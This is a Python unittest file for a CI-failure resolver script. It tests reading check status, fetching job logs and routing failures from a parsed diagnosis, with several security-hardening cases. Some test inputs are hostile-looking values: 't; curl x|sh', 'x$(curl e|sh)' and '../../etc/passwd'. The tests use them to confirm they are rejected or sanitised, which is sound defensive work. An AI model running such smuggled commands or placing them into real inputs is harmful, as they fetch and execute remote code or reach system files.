"""scripts/ci_failures.py (#283): the resolver's CI step facts — `status`, `logs` and `route`.

`status` and `logs` read through the fixture-replaying `gh` shim (`tests/fixtures/ci_failures_*`); `route` is pure.
The bounded re-read's constants are patched to 1 try / 0 s, and a "registers on a later read" case mocks the PR
read, since the shim answers one argv the same way every time.
"""

import contextlib
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parent.parent
SCRIPTS_DIR = REPO_ROOT / "scripts"
sys.path.insert(0, str(SCRIPTS_DIR))

import ci_failures  # noqa: E402
import ci_rollup  # noqa: E402
from tests.support import shimenv  # noqa: E402

SCRIPT = SCRIPTS_DIR / "ci_failures.py"
HEAD = "deadbeef00112233445566778899aabbccddeeff"
OTHER = "f" * 40


class _Base(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.scratch = str(Path(tmp.name).resolve())

    def _status(self, case, head=HEAD, expect_ci=False, tries=1):
        env = shimenv.intercepted_env(base_env=os.environ,
                                      extra={"GH_SHIM_FIXTURES": str(shimenv.fixture_case_dir(case))})
        with mock.patch.dict(os.environ, env, clear=True), \
                mock.patch.object(ci_rollup, "EXPECT_CI_TRIES", tries), \
                mock.patch.object(ci_rollup, "EXPECT_CI_DELAY", 0):
            payload, notices, decision = ci_failures.build_status(
                "octo/widgets", "88", head, "main", self.scratch, expect_ci)
        self.assertIsNone(decision)
        return payload, notices

    def _run(self, argv, case=None):
        extra = {"GH_SHIM_FIXTURES": str(shimenv.fixture_case_dir(case))} if case else None
        env = shimenv.intercepted_env(base_env=os.environ, extra=extra)
        return subprocess.run([sys.executable, str(SCRIPT)] + argv, capture_output=True, text=True, env=env)


class StatusTests(_Base):
    def test_a_red_head_reports_each_failing_check_with_its_base_tip_result(self):
        payload, notices = self._status("ci_failures_red")
        self.assertEqual(notices, [])
        self.assertEqual(payload["presence"], "checks")
        self.assertEqual(payload["head"], {"sha": HEAD, "matches": True})
        self.assertEqual(payload["ci"]["class"], "red")
        self.assertTrue(payload["ci"]["registered"])
        self.assertEqual(payload["base"]["class"], "pending")  # a base `build` is still in progress
        self.assertTrue(payload["base"]["read"])
        by_check = {entry["check"]: entry for entry in payload["failing"]}
        self.assertEqual(list(by_check), ["suite (ubuntu-24.04, py3.9)", "CI / build", "Release / build",
                                          "ci/jenkins", "ci/other", "external"])
        self.assertEqual({check: entry["base_result"] for check, entry in by_check.items()}, {
            "suite (ubuntu-24.04, py3.9)": "failing",  # matched on (workflow, name)
            "CI / build": "passing",
            "Release / build": "pending",
            "ci/jenkins": "absent",
            "ci/other": "failing",  # a status context, matched on its context
            "external": "pending",  # two base runs that disagree: mixed evidence is never `failing`
        })
        suite = by_check["suite (ubuntu-24.04, py3.9)"]
        self.assertEqual((suite["kind"], suite["workflow"], suite["run_id"], suite["job_id"]),
                         ("check-run", "CI", "100", "2"))
        jenkins = by_check["ci/jenkins"]
        self.assertEqual((jenkins["kind"], jenkins["workflow"], jenkins["run_id"], jenkins["job_id"]),
                         ("status-context", None, None, None))
        # A non-Actions `detailsUrl` yields no ids, and an empty workflow name reads as none.
        external = by_check["external"]
        self.assertEqual((external["workflow"], external["run_id"], external["job_id"]), (None, None, None))

    def test_the_payload_is_written_to_the_status_file(self):
        payload, _ = self._status("ci_failures_red")
        path = Path(self.scratch) / "ci" / "status.json"
        self.assertEqual(payload["status_path"], str(path))
        self.assertEqual(json.loads(path.read_text(encoding="utf-8")), payload)

    def test_a_moved_head_reports_matches_false(self):
        payload, _ = self._status("ci_failures_red", head=OTHER)
        self.assertEqual(payload["head"], {"sha": HEAD, "matches": False})

    def test_a_truncated_base_rollup_is_unread_never_absent(self):
        payload, notices = self._status("ci_failures_red_base_truncated")
        self.assertEqual((payload["base"]["read"], payload["base"]["has_checks"], payload["base"]["class"]),
                         (False, True, None))
        self.assertEqual({entry["base_result"] for entry in payload["failing"]}, {"unread"})
        self.assertTrue(any(n.startswith("CI_BASE_UNREAD:") for n in notices))

    def test_no_check_on_the_head_and_none_on_the_base_tip_is_no_ci(self):
        payload, notices = self._status("ci_failures_no_ci", expect_ci=True)
        self.assertEqual(payload["presence"], "no-ci")
        self.assertEqual(payload["ci"], {"class": "none", "fail_checks": [], "registered": False})
        self.assertEqual((payload["base"]["read"], payload["base"]["has_checks"]), (True, False))
        self.assertEqual(payload["failing"], [])
        self.assertTrue(any(n.startswith("CI_NOT_REGISTERED:") for n in notices))

    def test_no_check_on_the_head_while_the_base_tip_has_checks_is_not_registered(self):
        payload, notices = self._status("ci_failures_not_registered", expect_ci=True)
        self.assertEqual(payload["presence"], "not-registered")
        self.assertTrue(payload["base"]["has_checks"])
        self.assertTrue(any(n.startswith("CI_NOT_REGISTERED:") for n in notices))

    def test_without_expect_ci_no_not_registered_notice(self):
        payload, notices = self._status("ci_failures_not_registered")
        self.assertEqual(payload["presence"], "not-registered")
        self.assertFalse(any(n.startswith("CI_NOT_REGISTERED:") for n in notices))

    def test_a_failed_base_read_with_no_head_check_is_unknown(self):
        payload, notices = self._status("ci_failures_base_unread")
        self.assertEqual(payload["presence"], "unknown")
        self.assertEqual((payload["base"]["read"], payload["base"]["has_checks"]), (False, False))
        self.assertTrue(any(n.startswith("CI_BASE_UNREAD:") for n in notices))

    def test_an_auth_failure_on_the_pr_read_is_ok_and_unknown(self):
        payload, notices = self._status("ci_failures_auth_required")
        self.assertEqual(payload["presence"], "unknown")
        self.assertEqual(payload["head"], {"sha": None, "matches": False})
        self.assertIsNone(payload["ci"]["class"])
        self.assertTrue(any(n.startswith("CI_HEAD_UNREAD:") for n in notices))

    def test_expect_ci_rereads_until_the_head_is_reported_and_a_check_registers(self):
        lagging = {"headRefOid": OTHER, "statusCheckRollup": [{"name": "old", "conclusion": "SUCCESS"}]}
        empty = {"headRefOid": HEAD, "statusCheckRollup": []}
        registered = {"headRefOid": HEAD, "statusCheckRollup": [{"name": "suite", "status": "QUEUED"}]}
        reads = mock.Mock(side_effect=[(lagging, [], None), (empty, [], None), (registered, [], None)])
        with mock.patch.object(ci_failures.gh_pr_gather, "build_pr_facts", reads):
            payload, notices = self._status("ci_failures_not_registered", expect_ci=True, tries=5)
        self.assertEqual(reads.call_count, 3)
        self.assertEqual((payload["presence"], payload["ci"]["class"]), ("checks", "pending"))
        self.assertEqual(payload["failing"], [])
        self.assertFalse(any(n.startswith("CI_NOT_REGISTERED:") for n in notices))

    def test_expect_ci_stops_at_its_bound(self):
        empty = {"headRefOid": HEAD, "statusCheckRollup": []}
        reads = mock.Mock(return_value=(empty, [], None))
        with mock.patch.object(ci_failures.gh_pr_gather, "build_pr_facts", reads):
            payload, _ = self._status("ci_failures_not_registered", expect_ci=True, tries=3)
        self.assertEqual(reads.call_count, 1 + 3)
        self.assertEqual(payload["presence"], "not-registered")

    def test_a_pending_head_lists_no_failing_entry(self):
        rollup = [{"name": "a", "workflowName": "CI", "conclusion": "FAILURE",
                   "detailsUrl": "https://github.com/o/r/actions/runs/1/job/2"},
                  {"name": "b", "workflowName": "CI", "status": "IN_PROGRESS"}]
        reads = mock.Mock(return_value=({"headRefOid": HEAD, "statusCheckRollup": rollup}, [], None))
        with mock.patch.object(ci_failures.gh_pr_gather, "build_pr_facts", reads):
            payload, _ = self._status("ci_failures_not_registered")
        self.assertEqual((payload["ci"]["class"], payload["failing"]), ("pending", []))

    def test_a_check_failing_twice_in_one_workflow_gets_unique_identifiers(self):
        # One workflow's job run twice on the head (a `push` and a `pull_request` run) shares workflow and name.
        rollup = [{"__typename": "CheckRun", "name": "test", "workflowName": "CI", "status": "COMPLETED",
                   "conclusion": "FAILURE", "detailsUrl": "https://github.com/o/r/actions/runs/%d/job/%d" % (n, n)}
                  for n in (1, 2)]
        rollup.append({"__typename": "CheckRun", "name": "test", "workflowName": "Nightly", "status": "COMPLETED",
                       "conclusion": "FAILURE", "detailsUrl": "https://github.com/o/r/actions/runs/3/job/3"})
        reads = mock.Mock(return_value=({"headRefOid": HEAD, "statusCheckRollup": rollup}, [], None))
        with mock.patch.object(ci_failures.gh_pr_gather, "build_pr_facts", reads):
            payload, _ = self._status("ci_failures_not_registered")
        self.assertEqual([entry["check"] for entry in payload["failing"]],
                         ["CI / test #1", "CI / test #2", "Nightly / test"])

    def test_a_base_reply_that_is_not_utf8_reads_unread(self):
        reads = mock.Mock(return_value=({"headRefOid": HEAD, "statusCheckRollup": []}, [], None))
        undecodable = UnicodeDecodeError("utf-8", b"\xff", 0, 1, "invalid start byte")
        with mock.patch.object(ci_failures.gh_pr_gather, "build_pr_facts", reads), \
                mock.patch.object(ci_failures.process, "run", side_effect=undecodable):
            payload, notices = self._status("ci_failures_not_registered")
        self.assertEqual((payload["base"]["read"], payload["presence"]), (False, "unknown"))
        self.assertTrue(any(n.startswith("CI_BASE_UNREAD:") for n in notices))

    def test_job_ids_parse_only_an_actions_job_url(self):
        self.assertEqual(ci_failures._job_ids("https://github.com/o/r/actions/runs/12/job/34"), ("12", "34"))
        self.assertEqual(ci_failures._job_ids("https://github.com/o/r/actions/runs/12/job/34?pr=5"), ("12", "34"))
        for url in ("https://github.com/o/r/actions/runs/12", "https://github.com/o/r/actions/runs/x/job/34",
                    "https://evil.example/o/r/actions/runs/12/job/34", "", None, 7):
            self.assertEqual(ci_failures._job_ids(url), (None, None), url)


class LogsTests(_Base):
    def _logs(self):
        payload, _ = self._status("ci_failures_red")
        env = shimenv.intercepted_env(base_env=os.environ,
                                      extra={"GH_SHIM_FIXTURES": str(shimenv.fixture_case_dir("ci_failures_red"))})
        with mock.patch.dict(os.environ, env, clear=True):
            return ci_failures.build_logs("octo/widgets", payload, self.scratch)

    def test_a_fetched_log_is_written_whole_with_a_tail_slice(self):
        payload, notices, _ = self._logs()
        entry = payload["entries"][0]
        self.assertEqual((entry["check"], entry["log"], entry["reason"]), ("suite (ubuntu-24.04, py3.9)", "fetched", None))
        log = Path(entry["log_path"]).read_text(encoding="utf-8")
        self.assertEqual(entry["log_bytes"], len(log.encode("utf-8")))
        self.assertEqual(len(log.splitlines()), 451)
        sliced = Path(entry["slice_path"]).read_text(encoding="utf-8").splitlines()
        self.assertEqual(len(sliced), ci_failures.LOG_SLICE_LINES)
        self.assertEqual(sliced, log.splitlines()[-ci_failures.LOG_SLICE_LINES:])
        self.assertEqual(Path(entry["log_path"]).name, "1-suite-ubuntu-24-04-py3-9.log")
        self.assertTrue(any(n.startswith("CI_LOGS_UNAVAILABLE:") for n in notices))

    def test_a_shorter_log_slices_to_itself(self):
        payload, _, _ = self._logs()
        entry = payload["entries"][1]
        self.assertEqual(Path(entry["slice_path"]).read_text(encoding="utf-8"), "short log\n")

    def test_no_job_id_is_unavailable_and_a_failed_fetch_is_fetch_failed(self):
        payload, _, _ = self._logs()
        reasons = {entry["check"]: (entry["log"], entry["reason"], entry["log_path"]) for entry in payload["entries"]}
        self.assertEqual(reasons["Release / build"], ("unavailable", "fetch-failed", None))
        self.assertEqual(reasons["ci/jenkins"], ("unavailable", "no-actions-job", None))
        self.assertEqual(reasons["external"], ("unavailable", "no-actions-job", None))

    def test_a_log_that_is_not_utf8_is_fetch_failed(self):
        status = {"failing": [{"check": "a", "name": "a", "job_id": "7"}]}
        with mock.patch.object(ci_failures.process, "run",
                               side_effect=UnicodeDecodeError("utf-8", b"\xff", 0, 1, "invalid start byte")):
            payload, notices, _ = ci_failures.build_logs("octo/widgets", status, self.scratch)
        self.assertEqual((payload["entries"][0]["log"], payload["entries"][0]["reason"]), ("unavailable", "fetch-failed"))
        self.assertTrue(notices)

    def test_a_malformed_failing_entry_is_skipped(self):
        status = {"failing": ["not an entry", 7, {"check": "a", "name": "a", "job_id": None}]}
        payload, _notices, _ = ci_failures.build_logs("octo/widgets", status, self.scratch)
        self.assertEqual([(e["check"], e["reason"]) for e in payload["entries"]], [("a", "no-actions-job")])

    def test_a_hostile_check_name_stays_inside_the_scratch_dir(self):
        self.assertEqual(ci_failures._slug("../../etc/passwd"), "etc-passwd")
        self.assertEqual(ci_failures._slug("a/b\\c"), "a-b-c")
        self.assertEqual(ci_failures._slug("..."), "check")
        self.assertLessEqual(len(ci_failures._slug("x" * 500)), ci_failures.SLUG_MAX)

    def test_the_cli_envelope_carries_no_log_text(self):
        status = self._run(["status", "octo/widgets", "88", "--head", HEAD, "--base-ref", "main",
                            "--scratch", self.scratch], case="ci_failures_red")
        self.assertEqual(status.returncode, 0, msg=status.stderr)
        result = self._run(["logs", "octo/widgets", "--status", str(Path(self.scratch) / "ci" / "status.json"),
                            "--scratch", self.scratch], case="ci_failures_red")
        self.assertEqual(result.returncode, 0, msg=result.stderr)
        envelope = json.loads(result.stdout)
        self.assertEqual(envelope["status"], "ok")
        self.assertEqual(envelope["entries"][0]["log"], "fetched")
        # Positive control: the sentinel is in the fetched log, and nowhere in the envelope.
        self.assertIn("SENTINEL-LOG-TEXT-283", Path(envelope["entries"][0]["log_path"]).read_text(encoding="utf-8"))
        self.assertNotIn("SENTINEL-LOG-TEXT-283", result.stdout)


def _status_with(*entries):
    return {"failing": [dict({"workflow": "CI", "kind": "check-run", "run_id": "1", "job_id": "2"}, **entry)
                        for entry in entries]}


def _diagnosis(*lines):
    return "Some reasoning first.\n\n## Diagnosis\n" + "\n".join(lines) + "\n"


class RouteTests(unittest.TestCase):
    def _routes(self, status, text):
        payload, notices, decision = ci_failures.build_route(status, text)
        self.assertEqual((notices, decision), ([], None))
        return payload, {route["check"]: (route["route"], route["reason"]) for route in payload["routes"]}

    def test_each_cause_routes_by_the_script_rule(self):
        status = _status_with(
            {"check": "unit", "name": "unit", "base_result": "passing"},
            {"check": "lint", "name": "lint", "base_result": "failing"},
            {"check": "docs", "name": "docs", "base_result": "passing"},
            {"check": "e2e", "name": "e2e", "base_result": "absent"},
            {"check": "deploy", "name": "deploy", "base_result": "absent"},
        )
        payload, routes = self._routes(status, _diagnosis(
            "- `unit` · cause: pr · intent: regression · tests: `tests.test_a.T.test_x` — log 1-unit.log:40",
            "- `lint` · cause: base · intent: - · tests: (none identified) — red on main too",
            "- `docs` · cause: base · intent: - · tests: (none identified) — claimed, but main is green",
            "- `e2e` · cause: flaky · intent: - · tests: `e2e/login` — timed out once",
            "- `deploy` · cause: environment · intent: - · tests: (none identified) — runner lost",
        ))
        self.assertTrue(payload["readable"])
        self.assertEqual(routes, {
            "unit": ("reproduce", None),
            "lint": ("known-failure", None),
            "docs": ("card", "base-not-failing"),
            "e2e": ("card", "unverified-cause"),
            "deploy": ("card", "unverified-cause"),
        })
        unit = payload["routes"][0]
        self.assertEqual((unit["cause"], unit["intent"], unit["tests"]), ("pr", "regression", ["tests.test_a.T.test_x"]))
        self.assertEqual(payload["routes"][1]["intent"], None)

    def test_an_omitted_check_is_unreadable(self):
        status = _status_with({"check": "unit", "name": "unit", "base_result": "passing"},
                              {"check": "lint", "name": "lint", "base_result": "failing"})
        _payload, routes = self._routes(status, _diagnosis(
            "- `unit` · cause: pr · intent: unclear · tests: (none identified) — x"))
        self.assertEqual(routes, {"unit": ("reproduce", None), "lint": ("card", "unreadable")})

    def test_a_conflicting_duplicate_is_unreadable_and_an_agreeing_one_joins_its_tests(self):
        status = _status_with({"check": "unit", "name": "unit", "base_result": "failing"},
                              {"check": "lint", "name": "lint", "base_result": "failing"})
        payload, routes = self._routes(status, _diagnosis(
            "- `unit` · cause: pr · intent: regression · tests: `a` — x",
            "- `unit` · cause: pr · intent: unclear · tests: `a` — y",
            "- `lint` · cause: pr · intent: regression · tests: `a`, `b` — x",
            "- `lint` · cause: pr · intent: regression · tests: `b`, `c` — y",
        ))
        self.assertEqual(routes["unit"], ("card", "unreadable"))
        self.assertIsNone(payload["routes"][0]["cause"])
        self.assertEqual(routes["lint"], ("reproduce", None))
        self.assertEqual(payload["routes"][1]["tests"], ["a", "b", "c"])

    def test_an_unparsed_line_poisons_the_check_it_names(self):
        status = _status_with({"check": "unit", "name": "unit", "base_result": "passing"},
                              {"check": "lint", "name": "lint", "base_result": "failing"})
        _payload, routes = self._routes(status, _diagnosis(
            "- `unit` · cause: pr · intent: regression · tests: `a` — x",
            "- `unit` · cause: pr · intent: - · tests: `a` — a pr line with no intent",
            "- `lint` · cause: base · intent: - · tests: (none identified) — x",
        ))
        self.assertEqual(routes, {"unit": ("card", "unreadable"), "lint": ("known-failure", None)})

    def test_an_unparsed_line_naming_no_check_poisons_every_check(self):
        status = _status_with({"check": "unit", "name": "unit", "base_result": "failing"})
        _payload, routes = self._routes(status, _diagnosis(
            "- `unit` · cause: base · intent: - · tests: (none identified) — x",
            "- `mystery` · cause: weird · intent: - · tests: (none identified) — y",
        ))
        self.assertEqual(routes, {"unit": ("card", "unreadable")})

    def test_an_ambiguous_empty_or_sectionless_verdict_routes_every_check_to_the_card(self):
        status = _status_with({"check": "unit", "name": "unit", "base_result": "failing"})
        line = "- `unit` · cause: base · intent: - · tests: (none identified) — x"
        for text in (_diagnosis("code: AMBIGUOUS", line), "", "no section\n" + line, None):
            with self.subTest(text=text):
                payload, routes = self._routes(status, text)
                self.assertFalse(payload["readable"])
                self.assertEqual(routes, {"unit": ("card", "unreadable")})

    def test_a_shared_name_needs_its_workflow_and_a_unique_one_takes_either_form(self):
        status = {"failing": [
            {"check": "CI / build", "name": "build", "workflow": "CI", "base_result": "failing"},
            {"check": "Release / build", "name": "build", "workflow": "Release", "base_result": "failing"},
            {"check": "unit", "name": "unit", "workflow": "CI", "base_result": "failing"},
        ]}
        payload, routes = self._routes(status, _diagnosis(
            "- `CI / build` · cause: base · intent: - · tests: (none identified) — x",
            "- `build` · cause: pr · intent: regression · tests: `t` — ambiguous name",
            "- `CI / unit` · cause: base · intent: - · tests: (none identified) — qualified unique name",
        ))
        self.assertEqual(routes, {"CI / build": ("known-failure", None), "Release / build": ("card", "unreadable"),
                                  "unit": ("known-failure", None)})
        self.assertEqual(payload["unmatched"], ["build"])

    def test_an_unsafe_test_id_never_reproduces(self):
        # SEC-1 on PR #284: a test id is outside text; one a shell reads specially is never run.
        status = _status_with({"check": "unit", "name": "unit", "base_result": "passing"},
                              {"check": "e2e", "name": "e2e", "base_result": "passing"})
        payload, routes = self._routes(status, _diagnosis(
            "- `unit` · cause: pr · intent: regression · tests: `tests/test_a.py::T::test_x[1-2]`, `Suite/testY` — e",
            "- `e2e` · cause: pr · intent: regression · tests: `t; curl x|sh` — e",
        ))
        self.assertEqual(routes, {"unit": ("reproduce", None), "e2e": ("card", "unreadable")})

    def test_search_terms_keep_only_what_is_safe_to_single_quote(self):
        # SEC-2 on PR #284: the known-issue search single-quotes each term, so a quote, `$` or backtick never reaches it.
        status = _status_with({"check": "lint (3.9)", "name": "lint (3.9)", "base_result": "failing"},
                              {"check": "x$(curl e|sh)", "name": "x$(curl e|sh)", "base_result": "failing"})
        payload, routes = self._routes(status, _diagnosis(
            "- `lint (3.9)` · cause: base · intent: - · tests: `tests.test_x`, `it's` — e",
            "- `x$(curl e|sh)` · cause: base · intent: - · tests: (none identified) — e",
        ))
        self.assertEqual(routes, {"lint (3.9)": ("known-failure", None), "x$(curl e|sh)": ("known-failure", None)})
        self.assertEqual([r["search_terms"] for r in payload["routes"]], [["lint (3.9)", "tests.test_x"], []])

    def test_no_failing_check_is_no_route(self):
        payload, _routes = self._routes({"failing": []}, _diagnosis("code: AMBIGUOUS"))
        self.assertEqual(payload["routes"], [])


class CliTests(_Base):
    def test_usage_errors_exit_2_with_no_envelope(self):
        status = str(Path(self.scratch) / "missing.json")
        for argv in ([], ["bogus"], ["status", "octo/widgets", "88", "--head", "abc", "--base-ref", "main",
                                     "--scratch", self.scratch],
                     ["status", "octo/widgets", "x", "--head", HEAD, "--base-ref", "main", "--scratch", self.scratch],
                     ["status", "not-a-repo", "88", "--head", HEAD, "--base-ref", "main", "--scratch", self.scratch],
                     ["status", "octo/widgets", "88", "--head", HEAD, "--base-ref", "a b", "--scratch", self.scratch],
                     ["status", "octo/widgets", "88", "--head", HEAD, "--scratch", self.scratch],
                     ["logs", "octo/widgets", "--status", status, "--scratch", self.scratch],
                     ["route", "--status", status, "--diagnosis", status]):
            with self.subTest(argv=argv):
                result = self._run(argv)
                self.assertEqual(result.returncode, 2, msg=result.stdout + result.stderr)
                self.assertEqual(result.stdout.strip(), "")

    def test_an_untrusted_scratch_dir_reads_nothing(self):
        # SEC-3 on PR #284: a scratch dir another account can write is never read or written.
        os.chmod(self.scratch, 0o777)
        self.addCleanup(os.chmod, self.scratch, 0o700)
        payload, notices = self._status("ci_failures_red")
        self.assertEqual((payload["presence"], payload["failing"], payload["status_path"]), ("unknown", [], None))
        self.assertTrue(any(n.startswith("CI_SCRATCH_UNTRUSTED:") for n in notices))
        self.assertFalse((Path(self.scratch) / "ci" / "status.json").exists())

    def test_a_user_private_group_scratch_is_trusted(self):
        # Under umask 002 (a user-private group) the scratch dir is 0775 and files are 0664: still this user's alone.
        os.chmod(self.scratch, 0o775)
        self.addCleanup(os.chmod, self.scratch, 0o700)
        payload, notices = self._status("ci_failures_red")
        self.assertEqual(payload["presence"], "checks")
        self.assertFalse(any(n.startswith("CI_SCRATCH_UNTRUSTED:") for n in notices))
        status_path = Path(payload["status_path"])
        os.chmod(status_path, 0o664)
        result = self._run(["logs", "octo/widgets", "--status", str(status_path), "--scratch", self.scratch],
                           case="ci_failures_red")
        self.assertEqual(result.returncode, 0, msg=result.stderr)

    def test_logs_refuses_a_scratch_dir_another_account_can_write(self):
        status_path = Path(self.scratch) / "status.json"
        status_path.write_text(json.dumps({"failing": []}))
        other = Path(self.scratch) / "other"
        other.mkdir(mode=0o700)
        os.chmod(other, 0o777)
        result = self._run(["logs", "octo/widgets", "--status", str(status_path), "--scratch", str(other)])
        self.assertEqual(result.returncode, 2, msg=result.stdout + result.stderr)
        self.assertIn("CI_SCRATCH_UNTRUSTED", result.stderr)

    def test_logs_and_route_refuse_a_file_another_account_can_write(self):
        status_path = Path(self.scratch) / "status.json"
        status_path.write_text(json.dumps(_status_with({"check": "unit", "name": "unit", "base_result": "failing"})))
        verdict = Path(self.scratch) / "verdict.md"
        verdict.write_text(_diagnosis("- `unit` · cause: base · intent: - · tests: (none identified) — x"),
                           encoding="utf-8")
        ok = self._run(["route", "--status", str(status_path), "--diagnosis", str(verdict)])
        self.assertEqual(ok.returncode, 0, msg=ok.stderr)  # positive control: the same files, trusted
        for target in (status_path, verdict):
            with self.subTest(target=target.name):
                os.chmod(target, 0o666)
                try:
                    for argv in (["route", "--status", str(status_path), "--diagnosis", str(verdict)],
                                 ["logs", "octo/widgets", "--status", str(status_path), "--scratch", self.scratch]):
                        result = self._run(argv)
                        if argv[0] == "logs" and target == verdict:
                            continue
                        self.assertEqual(result.returncode, 2, msg=result.stdout + result.stderr)
                        self.assertIn("CI_SCRATCH_UNTRUSTED", result.stderr)
                finally:
                    os.chmod(target, 0o644)

    def test_route_cli_reads_the_status_file_and_the_verdict(self):
        status_path = Path(self.scratch) / "status.json"
        status_path.write_text(json.dumps(_status_with({"check": "unit", "name": "unit", "base_result": "failing"})))
        verdict = Path(self.scratch) / "verdict.md"
        verdict.write_text(_diagnosis("- `unit` · cause: base · intent: - · tests: (none identified) — x"),
                           encoding="utf-8")
        result = self._run(["route", "--status", str(status_path), "--diagnosis", str(verdict)])
        self.assertEqual(result.returncode, 0, msg=result.stderr)
        envelope = json.loads(result.stdout)
        self.assertEqual((envelope["status"], envelope["routes"][0]["route"]), ("ok", "known-failure"))


if __name__ == "__main__":
    unittest.main()
